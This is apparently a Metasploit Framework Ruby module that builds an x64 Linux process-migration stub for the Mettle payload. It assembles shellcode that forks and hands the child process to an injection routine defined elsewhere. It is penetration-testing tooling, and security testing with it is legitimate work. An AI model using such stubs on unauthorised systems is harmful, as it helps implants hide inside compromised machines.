# -*- coding: binary -*-
# frozen_string_literal: true

module Msf
  # Payload that supports migration on x64.
  module Payload::Linux::X64::Migrate
    # @param info [Hash] Payload metadata
    # @return [void]
    def initialize(info = {})
      super(
        update_info(
          info,
          'Name' => 'Linux Migration (x64)',
          'Description' => 'Migration stub x64',
          'Author' => ['Rapid7'],
          'License' => MSF_LICENSE,
          'Platform' => 'linux',
          'Arch' => ARCH_X64
        )
      )
    end

    #
    # Constructs the migrate stub on the fly.
    # @param opts [Hash] Transport stub options, including the process image
    # @return [String] Assembled migration stub
    #
    def generate(opts = {})
      # rax - payload address
      # rbx - pid of the current Mettle process
      # rcx - file descriptor of the current transport
      # rdx - address of the child readiness/release pipe descriptors
      asm = %(
      push rdx
      push rax
      push rcx
      push rbx
      mov rax, 57
      syscall                   ; fork()
      test rax, rax
      jz migrate_child
      int 3                    ; let the injector restore and resume the target

    migrate_child:
      #{generate_migrate(opts)}
    )

      Metasm::Shellcode.assemble(Metasm::X64.new, asm).encode_string
    end
  end
end
